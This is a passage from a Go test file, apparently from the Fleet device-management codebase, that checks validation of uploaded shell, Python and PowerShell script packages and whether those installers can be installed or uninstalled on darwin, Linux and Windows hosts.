		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{InstallerFile: tfr, Filename: "big.ipa"}
		_, err = svc.addMetadataToSoftwarePayload(ctx, payload, false)
		var badReq *fleet.BadRequestError
		require.ErrorAs(t, err, &badReq)
		require.ErrorIs(t, err, file.ErrInvalidInstaller)
		require.Equal(t, "Uploaded file is not a valid installer package.", badReq.Message)
	})

	t.Run("valid powershell script", func(t *testing.T) {
		scriptContents := "Write-Host 'Installing software'\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.ps1")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.ps1",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "ps1")
		require.NoError(t, err)
		require.Equal(t, "install-app", payload.Title)
		require.Equal(t, "", payload.Version)
		require.Equal(t, scriptContents, payload.InstallScript)
		require.Equal(t, "windows", payload.Platform)
		require.Equal(t, "ps1_packages", payload.Source)
		require.Empty(t, payload.BundleIdentifier)
		require.Empty(t, payload.PackageIDs)
		require.NotEmpty(t, payload.StorageID)
	})

	t.Run("powershell script with CRLF line endings is preserved", func(t *testing.T) {
		// Unlike sh/py, ps1 scripts run via powershell.exe on Windows,
		// where CRLF is the native line ending. They must not be normalized to LF.
		scriptContents := "Write-Host 'Installing software'\r\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.ps1")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.ps1",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "ps1")
		require.NoError(t, err)
		require.Equal(t, scriptContents, payload.InstallScript)
	})

	t.Run("valid python script", func(t *testing.T) {
		scriptContents := "#!/usr/bin/env python3\nprint('Installing software')\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.py")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.py",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "py")
		require.NoError(t, err)
		require.Equal(t, "install-app", payload.Title)
		require.Empty(t, payload.Version)
		require.Equal(t, scriptContents, payload.InstallScript)
		require.Equal(t, "linux", payload.Platform)
		require.Equal(t, "py_packages", payload.Source)
		require.Empty(t, payload.BundleIdentifier)
		require.Empty(t, payload.PackageIDs)
		require.NotEmpty(t, payload.StorageID)
		require.Equal(t, "py", payload.Extension)
	})

	t.Run("python script with CRLF line endings is normalized", func(t *testing.T) {
		scriptContents := "#!/usr/bin/env python3\r\nprint(\"crlf\")\r\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.py")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "install-app.py",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "py")
		require.NoError(t, err)
		require.Equal(t, "#!/usr/bin/env python3\nprint(\"crlf\")\n", payload.InstallScript)
		require.NotContains(t, payload.InstallScript, "\r")
	})

	t.Run("python script without shebang", func(t *testing.T) {
		scriptContents := "print('hello')\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.py")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.py",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "py")
		require.Error(t, err)
		require.Contains(t, err.Error(), "Script validation failed")
		require.Contains(t, err.Error(), "python shebang")
	})

	t.Run("python script with shell shebang", func(t *testing.T) {
		scriptContents := "#!/bin/bash\necho 'hello'\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.py")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.py",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "py")
		require.Error(t, err)
		require.Contains(t, err.Error(), "Script validation failed")
		require.Contains(t, err.Error(), "python shebang")
	})

	t.Run("invalid shebang", func(t *testing.T) {
		scriptContents := "#!/usr/bin/python\nprint('hello')\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.sh",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.Error(t, err)
		require.Contains(t, err.Error(), "Script validation failed")
		require.Contains(t, err.Error(), "Interpreter not supported")
	})

	t.Run("empty script", func(t *testing.T) {
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.sh",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.Error(t, err)
		require.Contains(t, err.Error(), "must not be empty")
	})

	t.Run("custom title preserved", func(t *testing.T) {
		scriptContents := "#!/bin/bash\necho 'test'\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.sh",
			Title:         "My Custom Title",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.NoError(t, err)
		require.Equal(t, "My Custom Title", payload.Title)
	})

	t.Run("file contents preserved verbatim", func(t *testing.T) {
		scriptContents := "#!/bin/bash\necho \"Test's 'quotes'\"\necho $VAR\n\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.sh",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.NoError(t, err)
		require.Equal(t, scriptContents, payload.InstallScript)
	})

	t.Run("ps1 with pwsh shebang returns powershell error", func(t *testing.T) {
		scriptContents := "#!/usr/bin/pwsh\nWrite-Host hi\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.ps1")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.ps1",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "ps1")
		require.Error(t, err)
		var bre *fleet.BadRequestError
		require.ErrorAs(t, err, &bre)
		require.Equal(t, `Script validation failed: PowerShell scripts must not start with a shebang ("#!").`, bre.Message)
	})

	t.Run("ps1 with env pwsh shebang returns powershell error", func(t *testing.T) {
		scriptContents := "#!/usr/bin/env pwsh\nWrite-Host hi\n"
		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.ps1")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "test.ps1",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "ps1")
		require.Error(t, err)
		var bre *fleet.BadRequestError
		require.ErrorAs(t, err, &bre)
		require.Equal(t, `Script validation failed: PowerShell scripts must not start with a shebang ("#!").`, bre.Message)
	})
}

func TestAddScriptPackageMetadataLargeScript(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	svc := newTestService(t, nil)

	t.Run("large shell script within saved limit", func(t *testing.T) {
		t.Parallel()
		// Generate a script larger than UnsavedScriptMaxRuneLen (10K) but within
		// SavedScriptMaxRuneLen (500K). Script packages are persisted via GitOps
		// and should use the saved script limit.
		scriptContents := "#!/bin/bash\n" + strings.Repeat("echo 'line'\n", 1000)
		require.Greater(t, len(scriptContents), fleet.UnsavedScriptMaxRuneLen)
		require.Less(t, len(scriptContents), fleet.SavedScriptMaxRuneLen)

		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.sh")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "large-install.sh",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "sh")
		require.NoError(t, err)
		require.Equal(t, scriptContents, payload.InstallScript)
	})

	t.Run("large powershell script within saved limit", func(t *testing.T) {
		t.Parallel()
		scriptContents := strings.Repeat("Write-Host 'line'\r\n", 1000)
		require.Greater(t, len(scriptContents), fleet.UnsavedScriptMaxRuneLen)
		require.Less(t, len(scriptContents), fleet.SavedScriptMaxRuneLen)

		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.ps1")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "large-install.ps1",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "ps1")
		require.NoError(t, err)
		require.Equal(t, scriptContents, payload.InstallScript)
	})

	t.Run("large python script within saved limit", func(t *testing.T) {
		t.Parallel()
		scriptContents := "#!/usr/bin/env python3\n" + strings.Repeat("print('line')\n", 1000)
		require.Greater(t, len(scriptContents), fleet.UnsavedScriptMaxRuneLen)
		require.Less(t, len(scriptContents), fleet.SavedScriptMaxRuneLen)

		tmpFile, err := os.CreateTemp(t.TempDir(), "test-*.py")
		require.NoError(t, err)
		defer tmpFile.Close()
		_, err = tmpFile.WriteString(scriptContents)
		require.NoError(t, err)

		tfr, err := fleet.NewKeepFileReader(tmpFile.Name())
		require.NoError(t, err)
		defer tfr.Close()

		payload := &fleet.UploadSoftwareInstallerPayload{
			InstallerFile: tfr,
			Filename:      "large-install.py",
		}

		err = svc.addScriptPackageMetadata(ctx, payload, "py")
		require.NoError(t, err)
		require.Equal(t, scriptContents, payload.InstallScript)
	})
}

// TestInstallShScriptOnDarwin tests that .sh scripts (stored as platform='linux')
// can be installed on darwin hosts.
func TestInstallShScriptOnDarwin(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	// Mock darwin host
	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			ID:           1,
			OrbitNodeKey: ptr.String("orbit_key"),
			Platform:     "darwin",
			TeamID:       ptr.Uint(1),
		}, nil
	}

	// Not an in-house app
	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return nil, nil
	}

	// Mock .sh installer metadata (platform='linux' as .sh files are stored)
	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID: 10,
			Name:        "script.sh",
			Extension:   "sh",
			Platform:    "linux", // .sh stored as linux
			TeamID:      ptr.Uint(1),
			TitleID:     ptr.Uint(100),
			SelfService: false,
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)

	// Label scoping check passes
	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	// No pending install
	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}

	// Reset retry attempts (no-op for test)
	ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
		return nil
	}

	// Capture that install request was inserted
	ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string, error) {
		return "install-uuid", nil
	}

	// Create admin user context
	ctx := viewer.NewContext(context.Background(), viewer.Viewer{
		User: &fleet.User{GlobalRole: ptr.String(fleet.RoleAdmin)},
	})

	// Install .sh on darwin should succeed (not return BadRequestError)
	err := svc.InstallSoftwareTitle(ctx, 1, 100)
	require.NoError(t, err, ".sh install on darwin should succeed")
	require.True(t, ds.InsertSoftwareInstallRequestFuncInvoked, "install request should be created")
}

// TestInstallerCompatibleWithHost verifies that .sh and .py script packages
// (stored as platform='linux') are compatible with any unix-like host.
func TestInstallerCompatibleWithHost(t *testing.T) {
	t.Parallel()

	installer := func(name, platform string) *fleet.SoftwareInstaller {
		return &fleet.SoftwareInstaller{Name: name, Platform: platform}
	}
	host := func(platform string) *fleet.Host { return &fleet.Host{Platform: platform} }

	cases := []struct {
		name      string
		installer *fleet.SoftwareInstaller
		host      *fleet.Host
		want      bool
	}{
		{".py on darwin", installer("script.py", "linux"), host("darwin"), true},
		{".py on ubuntu", installer("script.py", "linux"), host("ubuntu"), true},
		{".py on windows", installer("script.py", "linux"), host("windows"), false},
		{".sh on darwin", installer("script.sh", "linux"), host("darwin"), true},
		{".sh on ubuntu", installer("script.sh", "linux"), host("ubuntu"), true},
		{".sh on windows", installer("script.sh", "linux"), host("windows"), false},
		{".deb on darwin", installer("installer.deb", "linux"), host("darwin"), false},
		{".pkg on darwin", installer("app.pkg", "darwin"), host("darwin"), true},
		{".pkg on ubuntu", installer("app.pkg", "darwin"), host("ubuntu"), false},
		// uppercase filenames resolve the same as lowercase ones
		{".EXE on windows, no stored platform", installer("setup.EXE", ""), host("windows"), true},
		{".PKG on darwin, no stored platform", installer("app.PKG", ""), host("darwin"), true},
		{".PY on darwin", installer("script.PY", "linux"), host("darwin"), true},
	}
	for _, tt := range cases {
		t.Run(tt.name, func(t *testing.T) {
			require.Equal(t, tt.want, installerCompatibleWithHost(tt.installer, tt.host))
		})
	}
}

func TestExtensionFromFilename(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name     string
		filename string
		want     string
	}{
		{"lowercase exe", "setup.exe", "exe"},
		{"uppercase exe", "BANDIVIEW-SETUP-X64.EXE", "exe"},
		{"uppercase dmg", "Joplin-3.6.15-arm64.DMG", "dmg"},
		{"mixed case msi", "Installer.MsI", "msi"},
		{"no extension", "installer", ""},
		{"dots in name", "Dell-Command-Update_5.7.0_A00.EXE", "exe"},
		{"tarball gives back only the last part", "package.tar.gz", "gz"},
		{"uppercase tarball", "PACKAGE.TAR.GZ", "gz"},
	}
	for _, tt := range cases {
		t.Run(tt.name, func(t *testing.T) {
			require.Equal(t, tt.want, extensionFromFilename(tt.filename))
		})
	}
}

// TestInstallZipInstallerUsesStoredPlatform tests that .zip installers use the
// stored platform (windows or darwin) rather than inferring darwin from the extension.
func TestInstallZipInstallerUsesStoredPlatform(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			ID:           1,
			OrbitNodeKey: new("orbit_key"),
			Platform:     "windows",
			TeamID:       new(uint(1)),
		}, nil
	}

	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return nil, nil
	}

	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID: 10,
			Name:        "codex-x86_64-pc-windows-msvc.exe.zip",
			Extension:   "zip",
			Platform:    "windows",
			TeamID:      new(uint(1)),
			TitleID:     new(uint(100)),
			SelfService: false,
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)

	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}

	ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
		return nil
	}

	ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string, error) {
		return "install-uuid", nil
	}

	ctx := viewer.NewContext(context.Background(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	err := svc.InstallSoftwareTitle(ctx, 1, 100)
	require.NoError(t, err, ".zip windows installer on windows host should succeed")
	require.True(t, ds.InsertSoftwareInstallRequestFuncInvoked, "install request should be created")
}

// TestUninstallZipInstallerUsesStoredPlatform tests that .zip installers use the
// stored platform during uninstall, so a Windows host can uninstall a Windows
// .zip package without the helper inferring darwin from the extension.
func TestUninstallZipInstallerUsesStoredPlatform(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			ID:           1,
			OrbitNodeKey: new("orbit_key"),
			Platform:     "windows",
			TeamID:       new(uint(1)),
		}, nil
	}

	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID:              10,
			Name:                     "codex-x86_64-pc-windows-msvc.exe.zip",
			Extension:                "zip",
			Platform:                 "windows",
			TeamID:                   new(uint(1)),
			TitleID:                  new(uint(100)),
			UninstallScriptContentID: 20,
		}, nil
	}

	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}

	ds.GetAnyScriptContentsFunc = func(ctx context.Context, id uint) ([]byte, error) {
		return []byte("uninstall script"), nil
	}

	ds.InsertSoftwareUninstallRequestFunc = func(ctx context.Context, executionID string, hostID uint, softwareInstallerID uint, selfService bool) error {
		return nil
	}

	ctx := viewer.NewContext(context.Background(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	err := svc.UninstallSoftwareTitle(ctx, 1, 100)
	require.NoError(t, err, ".zip windows installer on windows host should uninstall")
	require.True(t, ds.InsertSoftwareUninstallRequestFuncInvoked, "uninstall request should be created")
}

// TestSelfServiceInstallZipInstallerUsesStoredPlatform tests that .zip
// installers use the stored platform during self-service install, so a Windows
// host can self-service install a Windows .zip package without the helper
// inferring darwin from the extension.
func TestSelfServiceInstallZipInstallerUsesStoredPlatform(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID: 10,
			Name:        "codex-x86_64-pc-windows-msvc.exe.zip",
			Extension:   "zip",
			Platform:    "windows",
			TeamID:      new(uint(1)),
			TitleID:     new(uint(100)),
			SelfService: true,
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)

	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
		return nil
	}

	ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string, error) {
		return "install-uuid", nil
	}

	host := &fleet.Host{
		ID:           1,
		OrbitNodeKey: new("orbit_key"),
		Platform:     "windows",
		TeamID:       new(uint(1)),
	}

	err := svc.SelfServiceInstallSoftwareTitle(context.Background(), host, 100)
	require.NoError(t, err, ".zip windows installer on windows host should self-service install")
	require.True(t, ds.InsertSoftwareInstallRequestFuncInvoked, "install request should be created")
}

// TestInstallShScriptOnWindowsFails tests that .sh scripts can't be installed on Windows hosts.
func TestInstallShScriptOnWindowsFails(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	// Mock Windows host
	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			ID:           1,
			OrbitNodeKey: ptr.String("orbit_key"),
			Platform:     "windows",
			TeamID:       ptr.Uint(1),
		}, nil
	}

	// Not an in-house app
	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return nil, nil
	}

	// Mock .sh installer metadata
	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID: 10,
			Name:        "script.sh",
			Extension:   "sh",
			Platform:    "linux",
			TeamID:      ptr.Uint(1),
			TitleID:     ptr.Uint(100),
			SelfService: false,
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)

	// Label scoping check passes
	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	// No pending install
	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}

	// Create admin user context
	ctx := viewer.NewContext(context.Background(), viewer.Viewer{
		User: &fleet.User{GlobalRole: ptr.String(fleet.RoleAdmin)},
	})

	// Install .sh on windows should fail with BadRequestError
	err := svc.InstallSoftwareTitle(ctx, 1, 100)
	require.Error(t, err, ".sh install on windows should fail")

	var bre *fleet.BadRequestError
	require.ErrorAs(t, err, &bre, "error should be BadRequestError")
	require.NotNil(t, bre)
	require.Contains(t, bre.Message, "can be installed only on macOS and Linux hosts")
}

// .py packages are stored with platform='linux', but the unix-like exception
// must still let them install on darwin hosts.
func TestInstallPyScriptOnUnixLike(t *testing.T) {
	t.Parallel()

	for _, platform := range []string{"linux", "darwin"} {
		t.Run(platform, func(t *testing.T) {
			t.Parallel()
			ds := new(mock.Store)
			svc := newTestService(t, ds)

			ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
				return &fleet.Host{
					ID:           1,
					OrbitNodeKey: new("orbit_key"),
					Platform:     platform,
					TeamID:       new(uint(1)),
				}, nil
			}

			ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
				return nil, nil
			}

			ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
				return &fleet.SoftwareInstaller{
					InstallerID: 10,
					Name:        "script.py",
					Extension:   "py",
					Platform:    "linux",
					TeamID:      new(uint(1)),
					TitleID:     new(uint(100)),
					SelfService: false,
				}, nil
			}
			mockSoftwarePackagesFromMetadata(ds)

			ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
				return true, nil
			}

			ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
				return nil, nil
			}

			ds.ResetNonPolicyInstallAttemptsFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint) error {
				return nil
			}

			ds.InsertSoftwareInstallRequestFunc = func(ctx context.Context, hostID uint, softwareInstallerID uint, opts fleet.HostSoftwareInstallOptions) (string, error) {
				return "install-uuid", nil
			}

			ctx := viewer.NewContext(context.Background(), viewer.Viewer{
				User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
			})

			err := svc.InstallSoftwareTitle(ctx, 1, 100)
			require.NoError(t, err, ".py install on %s should succeed", platform)
			require.True(t, ds.InsertSoftwareInstallRequestFuncInvoked, "install request should be created")
		})
	}
}

func TestInstallPyScriptOnWindowsFails(t *testing.T) {
	t.Parallel()
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
		return &fleet.Host{
			ID:           1,
			OrbitNodeKey: new("orbit_key"),
			Platform:     "windows",
			TeamID:       new(uint(1)),
		}, nil
	}

	ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
		return nil, nil
	}

	ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
		return &fleet.SoftwareInstaller{
			InstallerID: 10,
			Name:        "script.py",
			Extension:   "py",
			Platform:    "linux",
			TeamID:      new(uint(1)),
			TitleID:     new(uint(100)),
			SelfService: false,
		}, nil
	}
	mockSoftwarePackagesFromMetadata(ds)

	ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
		return true, nil
	}

	ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
		return nil, nil
	}

	ctx := viewer.NewContext(context.Background(), viewer.Viewer{
		User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
	})

	err := svc.InstallSoftwareTitle(ctx, 1, 100)
	require.Error(t, err, ".py install on windows should fail")

	var bre *fleet.BadRequestError
	require.ErrorAs(t, err, &bre, "error should be BadRequestError")
	require.NotNil(t, bre)
	require.Contains(t, bre.Message, "can be installed only on macOS and Linux hosts")
}

// .py packages are stored with platform='linux'. The uninstall gate has to
// honour the same unix-like exception as the install gate, or a package that
// installed fine on a darwin host can never be removed through Fleet.
func TestUninstallPyScriptOnUnixLike(t *testing.T) {
	t.Parallel()

	for _, platform := range []string{"linux", "darwin"} {
		t.Run(platform, func(t *testing.T) {
			t.Parallel()
			ds := new(mock.Store)
			svc := newTestService(t, ds)

			ds.HostFunc = func(ctx context.Context, id uint) (*fleet.Host, error) {
				return &fleet.Host{
					ID:           1,
					OrbitNodeKey: new("orbit_key"),
					Platform:     platform,
					TeamID:       new(uint(1)),
				}, nil
			}

			ds.GetInHouseAppMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint) (*fleet.SoftwareInstaller, error) {
				return nil, nil
			}

			ds.GetSoftwareInstallerMetadataByTeamAndTitleIDFunc = func(ctx context.Context, teamID *uint, titleID uint, withScriptContents bool) (*fleet.SoftwareInstaller, error) {
				return &fleet.SoftwareInstaller{
					InstallerID:              10,
					Name:                     "script.py",
					Extension:                "py",
					Platform:                 "linux",
					TeamID:                   new(uint(1)),
					TitleID:                  new(uint(100)),
					UninstallScriptContentID: 20,
				}, nil
			}
			mockSoftwarePackagesFromMetadata(ds)

			ds.IsSoftwareInstallerLabelScopedFunc = func(ctx context.Context, installerID, hostID uint) (bool, error) {
				return true, nil
			}

			ds.GetHostLastInstallDataFunc = func(ctx context.Context, hostID, installerID uint) (*fleet.HostLastInstallData, error) {
				return nil, nil
			}

			ds.GetAnyScriptContentsFunc = func(ctx context.Context, id uint) ([]byte, error) {
				return []byte("script"), nil
			}

			ds.InsertSoftwareUninstallRequestFunc = func(ctx context.Context, executionID string, hostID uint, softwareInstallerID uint, selfService bool) error {
				return nil
			}

			ctx := viewer.NewContext(t.Context(), viewer.Viewer{
				User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)},
			})

			err := svc.UninstallSoftwareTitle(ctx, 1, 100)
			require.NoError(t, err, ".py uninstall on %s should succeed", platform)
			require.True(t, ds.InsertSoftwareUninstallRequestFuncInvoked, "uninstall request should be created")
